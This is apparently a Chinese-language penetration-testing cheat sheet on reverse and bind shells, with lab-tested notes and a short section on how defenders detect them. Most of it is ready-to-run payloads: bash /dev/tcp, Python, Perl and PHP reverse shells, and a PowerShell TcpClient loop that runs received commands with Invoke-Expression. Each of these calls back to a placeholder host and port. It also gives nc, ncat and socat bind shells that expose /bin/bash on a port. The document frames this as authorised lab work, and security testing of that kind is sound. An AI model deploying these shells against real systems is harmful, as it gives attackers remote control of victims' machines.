# 反弹 Shell 对照（R-WEB-59）

- 服务：TCP 命令通道 ｜ 端口：`<PORT>`、`<CALLBACK_PORT>` ｜ 动作：在授权隔离环境验证常见语言反弹 Shell、PowerShell 命令循环与 nc/ncat 绑定 Shell ｜ 工具：`bash`、`python3`、`perl`、`php`、`pwsh`、`nc`、`ncat`、`socat` ｜ 适用系统与版本：Kali GNU/Linux Rolling（WSL2），bash、Python 3.14、PHP 8.4、Perl、PowerShell 7、nc 1.10、ncat 7.991、socat 1.8 ｜ 前提：仅在自建隔离靶场并取得授权；监听端与目标端网络互通；不要对公网开放监听端口 ｜ 占位符：`<CALLBACK_IP>`、`<PORT>`、`<CALLBACK_PORT>` ｜ 证据状态：靶场实测

## 回连监听

`ncat -lvkp '<PORT>'`
条件：攻击端或授权监听端等待目标回连、并希望在终端显示连接来源时使用。
作用：ncat 监听指定 TCP 端口并打印版本、监听地址与连接来源；本地靶场确认可接收来自回环地址的连接。需要发起回连测试时保持该终端交互，避免标准输入立即 EOF。
`nc -l -p '<PORT>'`
条件：目标环境使用传统 netcat 语义、需要兼容 `-l -p` 写法时使用。
作用：传统 nc 监听指定端口；部分 OpenBSD/macOS 版本的 `nc` 不支持 `-e`，但对端回连监听本身仍可使用，必要时改用 `ncat` 或 `socat`。

## Linux 常见反弹 Shell

`bash -c 'bash -i >& /dev/tcp/<CALLBACK_IP>/<PORT> 0>&1'`
条件：目标有 bash 且编译启用了 `/dev/tcp` 重定向，测试命令通道时使用。
作用：通过 bash 内置 TCP 重定向把交互式 bash 的标准输入/输出/错误接到监听端口；本地靶场发送 `echo SHELL_OK; id -u` 后收到命令执行结果与 uid 输出。
`python3 -c "import socket,subprocess,os;s=socket.create_connection(('<CALLBACK_IP>',<PORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])"`
条件：目标有 Python 3、需要不依赖 `/dev/tcp` 的通用回连时使用。
作用：建立 TCP 连接，把 socket 复制到标准输入/输出/错误，再启动交互式 `/bin/sh`；本地靶场收到 `SHELL_OK` 与 uid 输出。
`perl -e 'use Socket;$i="<CALLBACK_IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}'`
条件：目标有 Perl 及 Socket 模块时使用，适合没有 Python 或 nc 的测试环境。
作用：Perl 建立 TCP 连接并重定向标准流后 `exec` 交互 shell；本地靶场验证能执行命令并返回用户 uid。
`php -r '$s=fsockopen("<CALLBACK_IP>",<PORT>);if($s){exec("/bin/sh -i <&3 >&3 2>&3");}'`
条件：目标有 PHP CLI 或 Web 进程可执行 `php -r` 且 `exec` 未被禁用时使用。
作用：通过 `fsockopen` 建立连接，借助文件描述符 3 把 `/bin/sh` 的标准流接入 socket；本地靶场执行后返回 `SHELL_OK` 与 uid 输出。

## PowerShell 命令循环

`pwsh -NoP -NonI -Command "$c=New-Object Net.Sockets.TcpClient('<CALLBACK_IP>',<PORT>);$s=$c.GetStream();$r=New-Object IO.StreamReader($s);$w=New-Object IO.StreamWriter($s);$w.AutoFlush=$true;$w.WriteLine('PWSH_CONNECTED');while(($l=$r.ReadLine()) -ne 'exit'){$o=(iex $l 2>&1 | Out-String);$w.Write($o)};$c.Close()"`
条件：目标有 PowerShell 7 或兼容的 Windows PowerShell 环境，需要通过单行命令循环执行测试命令时使用。
作用：建立 TCP 客户端并用 StreamReader/StreamWriter 收发文本，连接后先发送握手行，再逐行读取命令、用 `Invoke-Expression` 执行并回写输出；本地靶场收到 `PWSH_CONNECTED`、`PWSH_SHELL_OK` 与 uid 输出。
`printf 'echo PWSH_SHELL_OK\nexit\n' | nc '<CALLBACK_IP>' '<PORT>'`
条件：已连接 PowerShell 回连、需要由测试端发送一条命令并正常结束循环时使用；本地靶场由监听端按行发送，验证服务端循环处理 `exit` 后退出。
作用：逐行发送命令与单独的 `exit`；服务端循环以 `ReadLine` 读到 `exit` 后退出。不要把 `exit` 与业务命令拼在同一条 `Invoke-Expression` 输入中，否则 `iex` 执行 `exit` 可能提前结束进程并丢失输出。

## 绑定 Shell 与替代写法

`nc -l -p '<PORT>' -e /bin/bash`
条件：目标可监听端口且允许从测试端主动连接，所用 nc 支持 `-e` 选项时使用。
作用：在目标上绑定 bash 到 TCP 端口；本地靶场用客户端连接并发送 `echo BIND_OK; id -u; exit`，收到执行结果与 uid 输出。
`ncat -lvkp '<PORT>' -e /bin/bash`
条件：目标安装 ncat 7.x、需要带监听日志和 `-e` 的绑定 Shell 时使用。
作用：ncat 监听并执行 `/bin/bash`；本地靶场确认监听、连接日志与命令执行成功。
`socat TCP-LISTEN:<PORT>,reuseaddr,fork EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane`
条件：nc/ncat 不支持 `-e`，或需要为绑定会话分配 PTY 时使用。
作用：socat 为每个连接启动带 PTY、stderr、setsid 与 sane 选项的登录 bash；本地靶场用 `nc` 客户端成功接入并执行交互命令（详见 [TTY与执行确认.md](TTY与执行确认.md)）。

## 预期输出与失败分支

- 回连/绑定成功后，监听端发送 `echo SHELL_OK; id -u` 会看到命令回显与当前用户 uid；不同 shell 的提示符、ANSI 色码和 locale 会影响原始字节。
- bash 无 `/dev/tcp`、没有 Python/Perl/PHP 可执行文件或 `exec`/`fsockopen` 被禁用时，对应回连命令会失败或直接退出；PowerShell 版本不兼容或执行策略限制也会导致无输出。
- 目标或中间防火墙阻断出站/入站 TCP、监听端口未放行或监听端提前关闭输入时，连接会超时、立即 EOF 或没有任何交互数据。
- PowerShell 命令循环中发送 `exit` 必须作为单独一行；把 `exit` 放在 `iex` 执行的复合命令中可能使进程提前结束。所有命令只应在自建隔离网络验证；测试结束后关闭监听端口。

## 对应检测观测

- 终端/EDR 进程链可观察到 `bash -c`、`python3 -c`、`perl -e`、`php -r`、`pwsh -Command` 中含 `/dev/tcp`、`socket`、`fsockopen`、`TcpClient` 与 `/bin/sh` 的特征，以及父进程为 Web 服务进程的异常子进程。
- 网络侧可观察到目标向固定外部/内网端口的出站 TCP 连接、目标端口突然出现监听套接字，以及连接建立后持续交互的数据流；WAF/代理日志可见命令参数。
- 审计日志（auditd、进程创建审计）会记录解释器命令行与 uid；如在共享靶场执行，应限制源地址并删除测试期间生成的临时监听文件和日志。

## 来源与许可

- 项目自行补写，MIT 许可；bash、Python、Perl、PHP、PowerShell 回连命令以及 nc/ncat/socat 绑定 Shell 在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场实测。
- nc 为传统 netcat 1.10，ncat 为 Nmap 项目 7.991，socat 为 1.8；PowerShell 为 MIT 许可，PHP、Python、Perl、bash、ncat、socat 许可以各自仓库为准。
